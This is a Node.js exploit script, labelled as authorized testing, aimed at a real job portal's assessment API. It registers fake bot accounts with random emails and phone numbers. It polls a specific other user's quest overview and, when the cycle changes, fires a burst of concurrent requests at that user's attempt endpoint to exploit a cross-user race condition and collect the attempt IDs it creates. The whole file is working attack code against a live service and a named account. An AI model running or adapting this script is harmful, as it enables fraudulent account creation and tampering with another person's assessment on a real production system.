// payload.js — flip-triggered cross-user lazy-create burst (authorized testing).
// Waits until POLL_FROM_TS, polls main's non-creating overview every 2s, and
// fires BURST cache-busted GETs at /quests/aiq26/users/352700066/attempts/current
// the moment ongoingCycle exceeds BASELINE_CYCLE. Prints every distinct attemptId.
import https from 'node:https';

const RESMAN = 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0';
const ASSESS = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-assessment-services/v0';
const TARGET_USER = '352700066';
const H309 = { 'Content-Type': 'application/json', appid: '309', systemid: '104' };
const HCAMP = { 'Content-Type': 'application/json', appid: '309', systemid: 'naukri-campus' };

const POLL_FROM = Number(process.env.POLL_FROM_TS || '0') * 1000;
const BASELINE = Number(process.env.BASELINE_CYCLE || '0');
const BURST = Number(process.env.BURST || '10');

const AGENT = new https.Agent({ keepAlive: true, maxSockets: 1024 });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const randInt = (n) => Math.floor(Math.random() * n);

function req(url, { method = 'GET', headers = {}, body, cookie = '' } = {}) {
  return new Promise((resolve) => {
    const u = new URL(url);
    const h = { ...headers, ...(cookie ? { Cookie: cookie } : {}) };
    let payload = null;
    if (body) { payload = JSON.stringify(body); h['Content-Length'] = Buffer.byteLength(payload); }
    const r = https.request({ hostname: u.hostname, path: u.pathname + u.search, method, headers: h, agent: AGENT, timeout: 20000 }, (res) => {
      let data = '';
      res.on('data', (c) => (data += c));
      res.on('end', () => resolve({ status: res.statusCode, text: data, setCookie: (res.headers['set-cookie'] || []).map((c) => c.split(';')[0]).join('; ') }));
    });
    r.on('error', (e) => resolve({ status: 'ERR', text: String(e).substring(0, 160), setCookie: '' }));
    r.on('timeout', () => { r.destroy(); resolve({ status: 'TIMEOUT', text: '', setCookie: '' }); });
    if (payload) r.write(payload);
    r.end();
  });
}

async function createAccount() {
  const email = `bot.${Date.now()}.${randInt(100000000)}@gmail.com`;
  const mobile = '9' + String(100000000 + randInt(899999999));
  const r = await req(`${RESMAN}/account`, {
    method: 'POST',
    headers: H309,
    body: { name: 'Bot', email, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true }
  });
  return { cookie: r.setCookie, status: r.status };
}

async function ongoingCycle(cookie) {
  const r = await req(`${ASSESS}/quests/aiq26/users/${TARGET_USER}/overview`, { method: 'POST', headers: HCAMP, cookie, body: {} });
  try { return { cycle: JSON.parse(r.text).questMeta?.ongoingCycle, status: r.status }; } catch (e) { return { cycle: null, status: r.status }; }
}

async function main() {
  if (!POLL_FROM || !BASELINE) { console.log('PAYLOAD_ERROR POLL_FROM_TS/BASELINE_CYCLE missing'); process.exit(1); }
  if (Date.now() > POLL_FROM + 20 * 60 * 1000) { console.log(`TOO_LATE now=${Date.now()} pollFrom=${POLL_FROM}`); return; }

  const acc = await createAccount();
  console.log(`ACCOUNT status=${acc.status} cookie=${acc.cookie ? 'yes' : 'no'}`);
  if (!acc.cookie) { console.log('NO_ACCOUNT_COOKIE'); return; }

  while (Date.now() < POLL_FROM) await sleep(Math.min(POLL_FROM - Date.now(), 2000));

  let cycle = BASELINE;
  const deadline = Date.now() + 12 * 60 * 1000;
  for (;;) {
    const o = await ongoingCycle(acc.cookie);
    if (o.cycle) cycle = o.cycle;
    console.log(`POLL ${new Date().toISOString()} cycle=${cycle} status=${o.status}`);
    if (Number(cycle) > BASELINE) break;
    if (Date.now() > deadline) { console.log('NO_FLIP'); return; }
    await sleep(o.status === 200 ? 2000 : 5000);
  }
  console.log(`FLIP cycle=${cycle} bursting`);

  const ts = Date.now();
  const jobs = [];
  for (let i = 0; i < BURST; i++) {
    jobs.push(req(`${ASSESS}/quests/aiq26/users/${TARGET_USER}/attempts/current?r=${i}_${ts}_${randInt(1000000)}`, { headers: HCAMP, cookie: acc.cookie }));
  }
  const results = await Promise.all(jobs);
  const counts = {};
  for (const r of results) {
    let j = null;
    try { j = JSON.parse(r.text); } catch (e) { /* non-JSON */ }
    const id = j && (j.attemptId || (j.data && j.data.attemptId));
    const key = id || `msg:${r.status}`;
    counts[key] = (counts[key] || 0) + 1;
  }
  for (const [k, v] of Object.entries(counts)) if (!k.startsWith('msg')) console.log(`ATTEMPT_ID=${k} hits=${v}`);
  console.log('BURST_SUMMARY ' + JSON.stringify(counts));
}

main().catch((e) => { console.log('PAYLOAD_ERROR ' + String(e)); process.exit(1); });
